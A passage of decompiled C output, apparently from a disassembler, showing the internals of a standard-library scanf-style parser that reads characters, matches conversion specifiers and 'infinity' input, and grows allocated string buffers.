            *(undefined8 *)(puVar34 + -8) = 0x42b151;
            FUN_004221c0(local_478,(int)(char)(byte)local_650);
          }
          else {
            local_478._0_8_ = (char *)(local_478._0_8_ + 1);
            *(byte *)uVar16 = (byte)local_650;
          }
          if (iVar13 == 0) goto LAB_00426063;
        }
        ppppppuVar17 = pppppppuVar31[1];
        if (ppppppuVar17 < pppppppuVar31[2]) {
          pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
          uVar11 = (uint)*(byte *)ppppppuVar17;
          local_650 = (uint *******)CONCAT44(local_650._4_4_,uVar11);
LAB_00426667:
          if (*(int *)(local_680[0xe] + (long)(int)uVar11 * 4) == 0x69) {
            uVar16 = local_478._0_8_;
            if (iVar13 < 1) {
              if (local_478._0_8_ == local_478._8_8_) {
                *(undefined8 *)(puVar34 + -8) = 0x42b121;
                FUN_004221c0(local_478,(int)(char)(byte)local_650,(ulong)local_650 & 0xff);
              }
              else {
                local_478._0_8_ = (char *)(local_478._0_8_ + 1);
                *(byte *)uVar16 = (byte)local_650;
              }
              iVar13 = -1;
            }
            else {
              iVar13 = iVar13 + -1;
              if (local_478._0_8_ == local_478._8_8_) {
                *(undefined8 *)(puVar34 + -8) = 0x42b0d7;
                FUN_004221c0(local_478,(int)(char)(byte)local_650);
              }
              else {
                local_478._0_8_ = (char *)(local_478._0_8_ + 1);
                *(byte *)uVar16 = (byte)local_650;
              }
              pppppppuVar41 = local_668;
              ppcVar43 = local_660;
              iVar12 = local_68c;
              if (iVar13 == 0) goto switchD_00423364_default;
            }
            ppppppuVar17 = pppppppuVar31[1];
            if (ppppppuVar17 < pppppppuVar31[2]) {
              pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
              uVar15 = (ulong)*(byte *)ppppppuVar17;
            }
            else {
              *(undefined8 *)(puVar34 + -8) = 0x42b097;
              uVar11 = FUN_00430d40(pppppppuVar31);
              uVar15 = (ulong)uVar11;
              pppppppuVar41 = local_668;
              ppcVar43 = local_660;
              iVar12 = local_68c;
              if (uVar11 == 0xffffffff) goto switchD_00423364_default;
            }
            pppppppuVar41 = local_668;
            ppcVar43 = local_660;
            iVar12 = local_68c;
            if (*(int *)(local_680[0xe] + (uVar15 & 0xff) * 4) != 0x6e)
            goto switchD_00423364_default;
            if (iVar13 < 0) {
              iVar13 = 0;
            }
            uVar16 = local_478._0_8_;
            iVar13 = iVar13 + -1;
            if (local_478._0_8_ == local_478._8_8_) {
              *(undefined8 *)(puVar34 + -8) = 0x42b077;
              FUN_004221c0(local_478,(int)(char)uVar15);
            }
            else {
              local_478._0_8_ = (char *)(local_478._0_8_ + 1);
              *(char *)uVar16 = (char)uVar15;
            }
            pppppppuVar41 = local_668;
            ppcVar43 = local_660;
            iVar12 = local_68c;
            if (iVar13 == 0) goto switchD_00423364_default;
            ppppppuVar17 = pppppppuVar31[1];
            if (ppppppuVar17 < pppppppuVar31[2]) {
              pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
              uVar15 = (ulong)*(byte *)ppppppuVar17;
            }
            else {
              *(undefined8 *)(puVar34 + -8) = 0x42b037;
              uVar11 = FUN_00430d40(pppppppuVar31);
              uVar15 = (ulong)uVar11;
              pppppppuVar41 = local_668;
              ppcVar43 = local_660;
              iVar12 = local_68c;
              if (uVar11 == 0xffffffff) goto switchD_00423364_default;
            }
            pppppppuVar41 = local_668;
            ppcVar43 = local_660;
            iVar12 = local_68c;
            if (*(int *)(local_680[0xe] + (uVar15 & 0xff) * 4) != 0x69)
            goto switchD_00423364_default;
            if (iVar13 < 0) {
              iVar13 = 0;
            }
            uVar16 = local_478._0_8_;
            iVar13 = iVar13 + -1;
            if (local_478._0_8_ == local_478._8_8_) {
              *(undefined8 *)(puVar34 + -8) = 0x42b017;
              FUN_004221c0(local_478,(int)(char)uVar15);
            }
            else {
              local_478._0_8_ = (char *)(local_478._0_8_ + 1);
              *(char *)uVar16 = (char)uVar15;
            }
            pppppppuVar41 = local_668;
            ppcVar43 = local_660;
            iVar12 = local_68c;
            if (iVar13 == 0) goto switchD_00423364_default;
            ppppppuVar17 = pppppppuVar31[1];
            if (ppppppuVar17 < pppppppuVar31[2]) {
              pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
              uVar15 = (ulong)*(byte *)ppppppuVar17;
            }
            else {
              *(undefined8 *)(puVar34 + -8) = 0x42a1d2;
              uVar11 = FUN_00430d40(pppppppuVar31);
              uVar15 = (ulong)uVar11;
              pppppppuVar41 = local_668;
              ppcVar43 = local_660;
              iVar12 = local_68c;
              if (uVar11 == 0xffffffff) goto switchD_00423364_default;
            }
            pppppppuVar41 = local_668;
            ppcVar43 = local_660;
            iVar12 = local_68c;
            if (*(int *)(local_680[0xe] + (uVar15 & 0xff) * 4) != 0x74)
            goto switchD_00423364_default;
            if (iVar13 < 0) {
              iVar13 = 0;
            }
            uVar16 = local_478._0_8_;
            if (local_478._0_8_ == local_478._8_8_) {
              *(undefined8 *)(puVar34 + -8) = 0x42a1ff;
              FUN_004221c0(local_478,(int)(char)uVar15);
            }
            else {
              local_478._0_8_ = (char *)(local_478._0_8_ + 1);
              *(char *)uVar16 = (char)uVar15;
            }
            pppppppuVar41 = local_668;
            ppcVar43 = local_660;
            iVar12 = local_68c;
            if (iVar13 == 1) goto switchD_00423364_default;
            ppppppuVar17 = pppppppuVar31[1];
            if (ppppppuVar17 < pppppppuVar31[2]) {
              pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
              local_650 = (uint *******)CONCAT44(local_650._4_4_,(uint)*(byte *)ppppppuVar17);
            }
            else {
              *(undefined8 *)(puVar34 + -8) = 0x42a24e;
              iVar13 = FUN_00430d40(pppppppuVar31);
              local_650 = (uint *******)CONCAT44(local_650._4_4_,iVar13);
              pppppppuVar41 = local_668;
              ppcVar43 = local_660;
              iVar12 = local_68c;
              if (iVar13 == -1) goto switchD_00423364_default;
            }
            pppppppuVar42 = (uint *******)((long)pppppppuVar39 + 7);
            pppppppuVar41 = local_668;
            ppcVar43 = local_660;
            iVar12 = local_68c;
            if (*(int *)(local_680[0xe] + ((ulong)local_650 & 0xff) * 4) != 0x79)
            goto switchD_00423364_default;
            uVar16 = local_478._0_8_;
            if (local_478._0_8_ == local_478._8_8_) {
              *(undefined8 *)(puVar34 + -8) = 0x42a226;
              FUN_004221c0(local_478,(int)(char)(byte)local_650);
              pppppppuVar30 = (uint *******)local_478._0_8_;
            }
            else {
              local_478._0_8_ = local_478._0_8_ + 1;
              *(byte *)uVar16 = (byte)local_650;
              pppppppuVar30 = (uint *******)local_478._0_8_;
            }
            goto LAB_004236f1;
          }
          *(undefined8 *)(puVar34 + -8) = 0x42b10d;
          FUN_00431cd0(pppppppuVar31);
LAB_00426063:
          pppppppuVar42 = (uint *******)((long)pppppppuVar39 + 2);
          pppppppuVar30 = (uint *******)local_478._0_8_;
          goto LAB_004236f1;
        }
        *(undefined8 *)(puVar34 + -8) = 0x42b12b;
        uVar11 = FUN_00430d40(pppppppuVar31);
        local_650 = (uint *******)CONCAT44(local_650._4_4_,uVar11);
        if (uVar11 != 0xffffffff) {
          uVar11 = uVar11 & 0xff;
          goto LAB_00426667;
        }
LAB_0042a80b:
        pppppppuVar42 = (uint *******)((long)pppppppuVar39 + 2);
        local_6a4 = *(int *)(in_FS_OFFSET + -0x18);
        pppppppuVar30 = (uint *******)local_478._0_8_;
      }
      goto LAB_004236f1;
    }
    local_670 = (uint *******)CONCAT44(local_670._4_4_,uVar38);
    *(undefined8 *)(puVar34 + -8) = 0x4269f7;
    iVar12 = FUN_00430d40(pppppppuVar31);
    local_650 = (uint *******)CONCAT44(local_650._4_4_,iVar12);
    uVar38 = (uint)local_670;
    if (iVar12 != -1) goto LAB_004233f1;
    goto LAB_00423c71;
  case 0x43:
    if ((uint)local_688 == 0xffffffff) {
      uVar38 = 1;
    }
    uVar15 = 8;
    if ((local_690 & 8) == 0) goto LAB_00422fa8;
LAB_0042308c:
    ppppppuVar17 = pppppppuVar31[1];
    if (ppppppuVar17 < pppppppuVar31[2]) {
      pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
      local_650 = (uint *******)(ulong)*(byte *)ppppppuVar17;
    }
    else {
      local_678 = (uint *******)CONCAT44(local_678._4_4_,(int)uVar15);
      local_670 = (uint *******)CONCAT44(local_670._4_4_,uVar38);
      *(undefined8 *)(puVar34 + -8) = 0x427c65;
      iVar12 = FUN_00430d40(pppppppuVar31);
      uVar15 = (ulong)local_678 & 0xffffffff;
      local_650 = (uint *******)CONCAT44(local_650._4_4_,iVar12);
      uVar38 = (uint)local_670;
      if (iVar12 == -1) goto LAB_00427c90;
    }
    local_718 = (uint *******)local_598;
    auVar5._8_8_ = 0;
    auVar5._0_8_ = plStack_590;
    _local_598 = auVar5 << 0x40;
    local_670 = (uint *******)CONCAT44(local_670._4_4_,(int)uVar15);
    local_678 = (uint *******)(CONCAT71(local_678._1_7_,(char)(uVar15 >> 3)) & 0xffffffffffffff01);
    uVar11 = (uint)local_650;
    pppppppuVar42 = pppppppuVar39;
    local_650 = (uint *******)(long)(int)uVar38;
    while( true ) {
      local_58[0] = (undefined1)uVar11;
      if (((uint)local_670 == 0) && ((local_690 & 0x2100) != 0)) {
        lVar26 = *local_6a0;
        lVar40 = (long)local_6e8 * 4;
        if (local_6e0 == (uint *******)(lVar26 + lVar40)) {
          pppppppuVar39 = local_6e8;
          if ((long)local_650 <= (long)local_6e8) {
            pppppppuVar39 = local_650;
          }
          pppppppuVar39 = (uint *******)((long)pppppppuVar39 + (long)local_6e8);
          *(undefined8 *)(puVar34 + -8) = 0x42747b;
          lVar26 = FUN_0043cd50(lVar26,(long)pppppppuVar39 * 4);
          plVar21 = local_6a0;
          if (lVar26 == 0) {
            lVar26 = *local_6a0;
            *(undefined8 *)(puVar34 + -8) = 0x429653;
            lVar26 = FUN_0043cd50(lVar26,lVar40 + 4);
            if (lVar26 == 0) {
              local_68c = -1;
              pppppppuVar41 = local_668;
              ppcVar43 = local_660;
              iVar12 = local_68c;
              goto switchD_00423364_default;
            }
            *plVar21 = lVar26;
            local_6e0 = (uint *******)(lVar26 + lVar40);
            local_6e8 = (uint *******)((long)local_6e8 + 1);
          }
          else {
            *local_6a0 = lVar26;
            local_6e0 = (uint *******)(lVar26 + lVar40);
            local_6e8 = pppppppuVar39;
          }
        }
      }
      pppppppuVar39 = (uint *******)0x0;
      if ((byte)local_678 != '\x01') {
        pppppppuVar39 = local_6e0;
      }
      while( true ) {
        pppppppuVar42 = (uint *******)((long)pppppppuVar42 + 1);
        *(undefined8 *)(puVar34 + -8) = 0x42317c;
        lVar40 = FUN_00455b80(pppppppuVar39,local_58,1,local_718);
        if (lVar40 != -2) break;
        ppppppuVar17 = pppppppuVar31[1];
        if (ppppppuVar17 < pppppppuVar31[2]) {
          pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
          uVar11 = (uint)*(byte *)ppppppuVar17;
        }
        else {
          *(undefined8 *)(puVar34 + -8) = 0x423198;
          uVar11 = FUN_00430d40(pppppppuVar31);
          if (uVar11 == 0xffffffff) {
            *(undefined4 *)(in_FS_OFFSET + -0x18) = 0x54;
            pppppppuVar41 = local_668;
            ppcVar43 = local_660;
            iVar12 = local_68c;
            goto switchD_00423364_default;
          }
        }
        local_58[0] = (undefined1)uVar11;
      }
      if (lVar40 != 1) {
        *(undefined4 *)(in_FS_OFFSET + -0x18) = 0x54;
        pppppppuVar41 = local_668;
        ppcVar43 = local_660;
        iVar12 = local_68c;
        goto switchD_00423364_default;
      }
      local_6e0 = (uint *******)((long)local_6e0 + 4);
      if ((int)((uint)local_650 + -1) < 1) break;
      ppppppuVar17 = pppppppuVar31[1];
      if (ppppppuVar17 < pppppppuVar31[2]) {
        pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
        uVar11 = (uint)*(byte *)ppppppuVar17;
      }
      else {
        *(undefined8 *)(puVar34 + -8) = 0x427735;
        uVar11 = FUN_00430d40(pppppppuVar31);
        if (uVar11 == 0xffffffff) {
          pppppppuVar41 = local_668;
          ppcVar43 = local_660;
          iVar12 = -1;
          if (local_68c != 0) {
            iVar12 = local_68c;
          }
          goto switchD_00423364_default;
        }
      }
      local_650 = (uint *******)((long)local_650 + -1);
    }
    uVar15 = (ulong)local_670 & 0xffffffff;
    local_650 = (uint *******)CONCAT44(local_650._4_4_,uVar11);
    pppppppuVar30 = local_658;
    if ((uint)local_670 == 0) {
      if (((local_690 & 0x2100) != 0) &&
         ((uint *******)((long)local_6e0 - *local_6a0 >> 2) != local_6e8)) {
        uVar14 = 0;
LAB_00428196:
        plVar21 = local_6a0;
        local_670 = (uint *******)CONCAT44(local_670._4_4_,uVar14);
        *(undefined8 *)(puVar34 + -8) = 0x4281a2;
        lVar40 = FUN_0043cd50();
        uVar15 = (ulong)local_670 & 0xffffffff;
        if (lVar40 != 0) {
          *plVar21 = lVar40;
        }
      }
      goto LAB_00427178;
    }
    goto LAB_0042246e;
  case 0x53:
    goto switchD_0042324c_caseD_53;
  case 0x58:
  case 0x78:
    uVar15 = 0x10;
    break;
  case 0x5b:
switchD_00422a0f_caseD_18:
    goto LAB_00423f29;
  case 0x62:
    uVar15 = 2;
    break;
  case 99:
    goto switchD_00422a0f_caseD_20;
  case 100:
    local_690 = local_690 | 0x40;
  case 0x75:
    uVar15 = 10;
    break;
  case 0x69:
    local_690 = local_690 | 0x40;
    uVar15 = 0;
    break;
  case 0x6e:
    goto switchD_00422a0f_caseD_2b;
  case 0x6f:
    uVar15 = 8;
    break;
  case 0x70:
    uVar15 = 0x10;
    local_690 = local_690 & 0xfffffff9 | 0x1001;
    break;
  case 0x73:
    if ((local_690 & 1) == 0) {
      bVar45 = true;
      pppppppuVar30 = local_670;
      pppppppuVar42 = pppppppuVar39;
      if ((local_690 & 8) == 0) {
LAB_0042986b:
        pppppppuVar41 = local_668;
        ppcVar43 = local_660;
        iVar12 = local_68c;
        if ((local_690 & 0x2100) == 0) {
          if (local_6a8 == 0) {
            if ((uint)local_600 < 0x30) {
              uVar15 = local_600 & 0xffffffff;
              local_600 = CONCAT44(local_600._4_4_,(uint)local_600 + 8);
              plVar21 = (long *)(uVar15 + local_5f0);
            }
            else {
              plVar21 = plStack_5f8;
              plStack_5f8 = plStack_5f8 + 1;
            }
            local_6d8 = (uint *******)*plVar21;
          }
          else {
            uVar15 = *(ulong *)*local_6f8;
            local_588._0_8_ = *(long *)local_6f8[1];
            local_598._0_4_ = (undefined4)uVar15;
            uVar11 = local_598._0_4_;
            iVar13 = local_6a8 - 1;
            _local_598 = *local_6f8;
            if (iVar13 != 0) {
              uVar29 = uVar15 & 0xffffffff;
              bVar45 = false;
              do {
                uVar10 = (uint)uVar29;
                if (0x2f < uVar10) {
                  plStack_590 = (long *)(*(long *)(*local_6f8 + 8) + 8);
                  if (iVar13 != 1) {
                    plStack_590 = (long *)((long)plStack_590 + (ulong)(iVar13 - 1) * 8);
                  }
                  local_598 = (undefined1  [8])uVar15;
                  if (!bVar45) goto LAB_0042a17a;
                  break;
                }
                uVar29 = (ulong)(uVar10 + 8);
                bVar45 = true;
                iVar13 = iVar13 + -1;
                uVar10 = uVar10 + 8;
              } while (iVar13 != 0);
              uVar11 = uVar10;
              local_598._0_4_ = uVar11;
            }
LAB_0042a17a:
            if (uVar11 < 0x30) {
              plVar21 = (long *)((ulong)uVar11 + *(long *)local_6f8[1]);
              local_598._0_4_ = uVar11 + 8;
            }
            else {
              plVar21 = plStack_590;
              plStack_590 = plStack_590 + 1;
            }
            local_6d8 = (uint *******)*plVar21;
          }
          if (local_6d8 == (uint *******)0x0) goto switchD_00423364_default;
        }
        else {
          if (local_6a8 == 0) {
            if ((uint)local_600 < 0x30) {
              uVar15 = local_600 & 0xffffffff;
              local_600 = CONCAT44(local_600._4_4_,(uint)local_600 + 8);
              plVar21 = (long *)(uVar15 + local_5f0);
            }
            else {
              plVar21 = plStack_5f8;
              plStack_5f8 = plStack_5f8 + 1;
            }
            plVar21 = (long *)*plVar21;
          }
          else {
            _local_598 = *local_6f8;
            local_588._0_8_ = *(long *)local_6f8[1];
            iVar13 = local_6a8 - 1;
            uVar11 = (uint)*(undefined8 *)*local_6f8;
            if (iVar13 != 0) {
              bVar45 = false;
              uVar10 = uVar11;
              do {
                if (0x2f < uVar10) {
                  plStack_590 = (long *)(*(long *)(*local_6f8 + 8) + 8);
                  if (iVar13 != 1) {
                    plStack_590 = (long *)((long)plStack_590 + (ulong)(iVar13 - 1) * 8);
                  }
                  local_598 = (undefined1  [8])*(undefined8 *)*local_6f8;
                  if (!bVar45) goto LAB_00429eb3;
                  local_598._0_4_ = uVar10;
                  goto LAB_00429e8b;
                }
                uVar10 = uVar10 + 8;
                bVar45 = true;
                iVar13 = iVar13 + -1;
              } while (iVar13 != 0);
              local_598._0_4_ = uVar10;
              uVar11 = uVar10;
            }
LAB_00429eb3:
            if (uVar11 < 0x30) {
              plVar21 = (long *)((ulong)uVar11 + *(long *)local_6f8[1]);
              local_598._0_4_ = uVar11 + 8;
            }
            else {
LAB_00429e8b:
              plVar21 = plStack_590;
              plStack_590 = plStack_590 + 1;
            }
            plVar21 = (long *)*plVar21;
          }
          local_6a0 = plVar21;
          if (plVar21 == (long *)0x0) goto switchD_00423364_default;
          local_670 = (uint *******)CONCAT44(local_670._4_4_,uVar38);
          *(undefined8 *)(puVar34 + -8) = 0x4298d5;
          local_678 = pppppppuVar30;
          local_6d8 = (uint *******)FUN_0043c4b0(100);
          *plVar21 = (long)local_6d8;
          if (local_6d8 == (uint *******)0x0) {
            pppppppuVar41 = local_668;
            ppcVar43 = local_660;
            iVar12 = -1;
            if ((local_690 & 0x2000) == 0) {
              iVar12 = local_68c;
            }
            goto switchD_00423364_default;
          }
          if (local_700 == (ulong *)0x0) {
LAB_00429d45:
            puVar27 = puVar34 + -0x120;
            *(undefined8 *)(puVar34 + -8) = *(undefined8 *)(puVar34 + -8);
            uVar15 = 1;
            puVar22 = (ulong *)((ulong)(puVar34 + -0x111) & 0xfffffffffffffff0);
            *puVar22 = 0;
            puVar22[1] = (ulong)local_700;
            uVar29 = 0;
            local_700 = puVar22;
          }
          else {
            uVar29 = *local_700;
            uVar15 = uVar29 + 1;
            puVar27 = puVar34;
            if (uVar29 == 0x20) goto LAB_00429d45;
          }
          local_6e8 = (uint *******)0x64;
          *local_700 = uVar15;
          local_700[uVar29 + 2] = (ulong)local_6a0;
          puVar34 = puVar27;
          pppppppuVar30 = local_678;
          uVar38 = (uint)local_670;
        }
        if ((uint)local_650 == -1) goto LAB_0042a0d1;
        bVar45 = false;
        pppppppuVar42 = pppppppuVar39;
      }
      ppppppuVar17 = pppppppuVar31[1];
      if (ppppppuVar17 < pppppppuVar31[2]) {
        pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
        local_650 = (uint *******)CONCAT44(local_650._4_4_,(uint)*(byte *)ppppppuVar17);
      }
      else {
        local_670 = (uint *******)CONCAT44(local_670._4_4_,uVar38);
        *(undefined8 *)(puVar34 + -8) = 0x429fbe;
        local_678 = pppppppuVar30;
        iVar12 = FUN_00430d40();
        local_650 = (uint *******)CONCAT44(local_650._4_4_,iVar12);
        pppppppuVar30 = local_678;
        uVar38 = (uint)local_670;
        if (iVar12 == -1) goto LAB_00429fe9;
      }
      lVar40 = local_680[0xd];
      if ((*(byte *)(lVar40 + 1 + (long)(int)(uint)local_650 * 2) & 0x20) == 0) {
        pppppppuVar42 = (uint *******)((long)pppppppuVar42 + 1);
        if (bVar45) {
          uVar15 = (ulong)local_650 & 0xffffffff;
          do {
            uVar11 = uVar38;
            if ((0 < (int)uVar38) && (uVar11 = uVar38 - 1, uVar11 == 0)) {
              local_650._4_4_ = (undefined4)((ulong)local_650 >> 0x20);
              local_650 = (uint *******)CONCAT44(local_650._4_4_,(int)uVar15);
              uVar15 = 0;
              goto LAB_00422471;
            }
            ppppppuVar17 = pppppppuVar31[1];
            if (ppppppuVar17 < pppppppuVar31[2]) {
              pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
              uVar15 = (ulong)*(byte *)ppppppuVar17;
            }
            else {
              *(undefined8 *)(puVar34 + -8) = 0x429a39;
              uVar10 = FUN_00430d40();
              uVar15 = (ulong)uVar10;
              if (uVar10 == 0xffffffff) {
                local_650 = (uint *******)CONCAT44(local_650._4_4_,0xffffffff);
                local_6a4 = *(int *)(in_FS_OFFSET + (long)pppppppuVar30);
                uVar15 = 0;
                goto LAB_00422471;
              }
              lVar40 = local_680[0xd];
            }
            uVar10 = (uint)uVar15;
            if ((*(byte *)(lVar40 + 1 + (long)(int)uVar10 * 2) & 0x20) != 0) goto LAB_00429d0f;
            pppppppuVar42 = (uint *******)((long)pppppppuVar42 + 1);
            bVar45 = 0 < (int)uVar38;
            uVar38 = uVar11;
          } while (bVar45);
          while( true ) {
            ppppppuVar17 = pppppppuVar31[1];
            if (ppppppuVar17 < pppppppuVar31[2]) {
              pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
              uVar10 = (uint)*(byte *)ppppppuVar17;
            }
            else {
              *(undefined8 *)(puVar34 + -8) = 0x429a19;
              uVar10 = FUN_00430d40();
              if (uVar10 == 0xffffffff) {
                local_650 = (uint *******)CONCAT44(local_650._4_4_,0xffffffff);
                local_6a4 = *(int *)(in_FS_OFFSET + (long)pppppppuVar30);
                uVar15 = 0;
                goto LAB_00422471;
              }
              lVar40 = local_680[0xd];
            }
            if ((*(byte *)(lVar40 + 1 + (long)(int)uVar10 * 2) & 0x20) != 0) break;
            pppppppuVar42 = (uint *******)((long)pppppppuVar42 + 1);
          }
LAB_00429d0f:
          local_650 = (uint *******)CONCAT44(local_650._4_4_,uVar10);
          *(undefined8 *)(puVar34 + -8) = 0x429d20;
          FUN_00431cd0();
          uVar15 = 0;
          goto LAB_00422471;
        }
        pppppppuVar28 = local_6d8;
        pppppppuVar33 = local_6e8;
        if ((local_690 & 0x2100) == 0) {
          uVar15 = (ulong)local_650 & 0xffffffff;
          do {
            pppppppuVar39 = (uint *******)((long)local_6d8 + 1);
            *(byte *)local_6d8 = (byte)uVar15;
            uVar11 = uVar38;
            if ((0 < (int)uVar38) && (uVar11 = uVar38 - 1, uVar11 == 0)) {
              local_650 = (uint *******)CONCAT44(local_650._4_4_,(int)uVar15);
              *(byte *)pppppppuVar39 = 0;
              pppppppuVar39 = (uint *******)((long)local_6d8 + 2);
              goto LAB_00429b5a;
            }
            ppppppuVar17 = pppppppuVar31[1];
            if (ppppppuVar17 < pppppppuVar31[2]) {
              pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
              uVar15 = (ulong)*(byte *)ppppppuVar17;
              local_6d8 = pppppppuVar39;
            }
            else {
              local_650 = local_6d8;
              *(undefined8 *)(puVar34 + -8) = 0x429b83;
              local_6d8 = pppppppuVar39;
              uVar15 = FUN_00430d40();
              pppppppuVar39 = local_650;
              if ((int)uVar15 == -1) {
                local_650 = (uint *******)CONCAT44(local_650._4_4_,0xffffffff);
                local_6a4 = *(int *)(in_FS_OFFSET + (long)pppppppuVar30);
                *(byte *)local_6d8 = 0;
                pppppppuVar39 = (uint *******)((long)pppppppuVar39 + 2);
                goto LAB_00429b5a;
              }
            }
            if ((*(byte *)(local_680[0xd] + 1 + (long)(int)uVar15 * 2) & 0x20) != 0) {
              local_650 = (uint *******)CONCAT44(local_650._4_4_,(int)uVar15);
              *(undefined8 *)(puVar34 + -8) = 0x42a08d;
              FUN_00431cd0();
              pppppppuVar41 = local_6e8;
              pppppppuVar39 = local_6d8;
              goto LAB_00429cc6;
            }
            pppppppuVar42 = (uint *******)((long)pppppppuVar42 + 1);
            bVar45 = 0 < (int)uVar38;
            uVar38 = uVar11;
          } while (bVar45);
          lVar40 = (long)pppppppuVar42 - (long)local_6d8;
          pppppppuVar41 = local_6d8;
          do {
            pppppppuVar42 = (uint *******)((long)pppppppuVar41 + lVar40);
            pppppppuVar39 = (uint *******)((long)pppppppuVar41 + 1);
            *(byte *)pppppppuVar41 = (byte)uVar15;
            ppppppuVar17 = pppppppuVar31[1];
            if (ppppppuVar17 < pppppppuVar31[2]) {
              pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
              uVar15 = (ulong)*(byte *)ppppppuVar17;
            }
            else {
              *(undefined8 *)(puVar34 + -8) = 0x429b2d;
              local_650 = pppppppuVar41;
              uVar15 = FUN_00430d40();
              pppppppuVar41 = local_650;
              if ((int)uVar15 == -1) {
                local_650 = (uint *******)CONCAT44(local_650._4_4_,0xffffffff);
                local_6a4 = *(int *)(in_FS_OFFSET + (long)pppppppuVar30);
                *(byte *)pppppppuVar39 = 0;
                pppppppuVar39 = (uint *******)((long)pppppppuVar41 + 2);
                goto LAB_00429b5a;
              }
            }
            pppppppuVar41 = pppppppuVar39;
          } while ((*(byte *)(local_680[0xd] + 1 + (long)(int)uVar15 * 2) & 0x20) == 0);
          local_650 = (uint *******)CONCAT44(local_650._4_4_,(int)uVar15);
          *(undefined8 *)(puVar34 + -8) = 0x42a070;
          FUN_00431cd0();
          pppppppuVar41 = local_6e8;
        }
        else {
          while( true ) {
            local_670 = pppppppuVar30;
            pppppppuVar39 = (uint *******)((long)pppppppuVar28 + 1);
            *(byte *)pppppppuVar28 = (byte)local_650;
            pppppppuVar41 = pppppppuVar33;
            if (pppppppuVar39 == (uint *******)(*local_6a0 + (long)pppppppuVar33)) {
              local_678 = (uint *******)((long)pppppppuVar33 * 2);
              *(undefined8 *)(puVar34 + -8) = 0x429c5c;
              lVar40 = FUN_0043cd50();
              if (lVar40 == 0) {
                pppppppuVar41 = (uint *******)((long)pppppppuVar33 + 1);
                *(undefined8 *)(puVar34 + -8) = 0x429f50;
                lVar40 = FUN_0043cd50();
                plVar21 = local_6a0;
                if (lVar40 == 0) {
                  pppppppuVar41 = local_668;
                  ppcVar43 = local_660;
                  if ((local_690 & 0x2000) == 0) {
                    local_6a0 = (long *)0x0;
                    *(byte *)(*plVar21 + -1 + (long)pppppppuVar33) = 0;
                    iVar12 = local_68c + 1;
                  }
                  else {
                    local_68c = -1;
                    iVar12 = local_68c;
                  }
                  goto switchD_00423364_default;
                }
                *local_6a0 = lVar40;
                pppppppuVar39 = (uint *******)(lVar40 + (long)pppppppuVar33);
              }
              else {
                pppppppuVar39 = (uint *******)(lVar40 + (long)pppppppuVar33);
                *local_6a0 = lVar40;
                pppppppuVar41 = local_678;
              }
            }
            if ((0 < (int)uVar38) && (uVar38 = uVar38 - 1, uVar38 == 0)) goto LAB_00429cc6;
            ppppppuVar17 = pppppppuVar31[1];
            if (ppppppuVar17 < pppppppuVar31[2]) {
              pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
              local_650 = (uint *******)CONCAT44(local_650._4_4_,(uint)*(byte *)ppppppuVar17);
            }
            else {
              *(undefined8 *)(puVar34 + -8) = 0x429c91;
              local_678 = pppppppuVar39;
              iVar12 = FUN_00430d40();
              local_650 = (uint *******)CONCAT44(local_650._4_4_,iVar12);
              pppppppuVar39 = local_678;
              if (iVar12 == -1) {
                local_6d8 = local_678;
                local_6a4 = *(int *)(in_FS_OFFSET + (long)local_670);
                pppppppuVar39 = local_6d8;
                goto LAB_00429cc6;
              }
            }
            if ((*(byte *)(local_680[0xd] + 1 + (long)(int)(uint)local_650 * 2) & 0x20) != 0) break;
            pppppppuVar42 = (uint *******)((long)pppppppuVar42 + 1);
            pppppppuVar28 = pppppppuVar39;
            pppppppuVar33 = pppppppuVar41;
            pppppppuVar30 = local_670;
          }
          *(undefined8 *)(puVar34 + -8) = 0x429f35;
          local_6e8 = pppppppuVar41;
          local_6d8 = pppppppuVar39;
          FUN_00431cd0();
          pppppppuVar41 = local_6e8;
          pppppppuVar39 = local_6d8;
        }
      }
      else {
        *(undefined8 *)(puVar34 + -8) = 0x429f96;
        FUN_00431cd0();
        pppppppuVar41 = local_6e8;
        pppppppuVar39 = local_6d8;
        pppppppuVar30 = local_658;
        if (bVar45) goto LAB_0042246e;
      }
LAB_00429cc6:
      local_6d8 = pppppppuVar39;
      local_6e8 = pppppppuVar41;
      plVar21 = local_6a0;
      *(byte *)local_6d8 = 0;
      pppppppuVar39 = (uint *******)((long)local_6d8 + 1);
      if (((local_690 & 0x2100) != 0) &&
         ((uint *******)((long)pppppppuVar39 - *local_6a0) != local_6e8)) {
        *(undefined8 *)(puVar34 + -8) = 0x429cfb;
        lVar40 = FUN_0043cd50();
        if (lVar40 != 0) {
          *plVar21 = lVar40;
        }
      }
LAB_00429b5a:
      local_6d8 = pppppppuVar39;
      local_68c = local_68c + 1;
      uVar15 = 0;
      local_6a0 = (long *)0x0;
      goto LAB_00422471;
    }
switchD_0042324c_caseD_53:
    uVar11 = 8;
    if ((local_690 & 8) == 0) {
LAB_00422d95:
      pppppppuVar41 = local_668;
      ppcVar43 = local_660;
      iVar12 = local_68c;
      if ((local_690 & 0x2100) == 0) {
        if (local_6a8 == 0) {
          if ((uint)local_600 < 0x30) {
            uVar15 = local_600 & 0xffffffff;
            local_600 = CONCAT44(local_600._4_4_,(uint)local_600 + 8);
            plVar21 = (long *)(uVar15 + local_5f0);
          }
          else {
            plVar21 = plStack_5f8;
            plStack_5f8 = plStack_5f8 + 1;
          }
          local_6e0 = (uint *******)*plVar21;
        }
        else {
          _local_598 = *local_6f8;
          local_588._0_8_ = *(long *)local_6f8[1];
          iVar13 = local_6a8 - 1;
          uVar11 = (uint)*(undefined8 *)*local_6f8;
          if (iVar13 != 0) {
            bVar45 = false;
            uVar10 = uVar11;
            do {
              if (0x2f < uVar10) {
                plStack_590 = (long *)(*(long *)(*local_6f8 + 8) + 8);
                if (iVar13 != 1) {
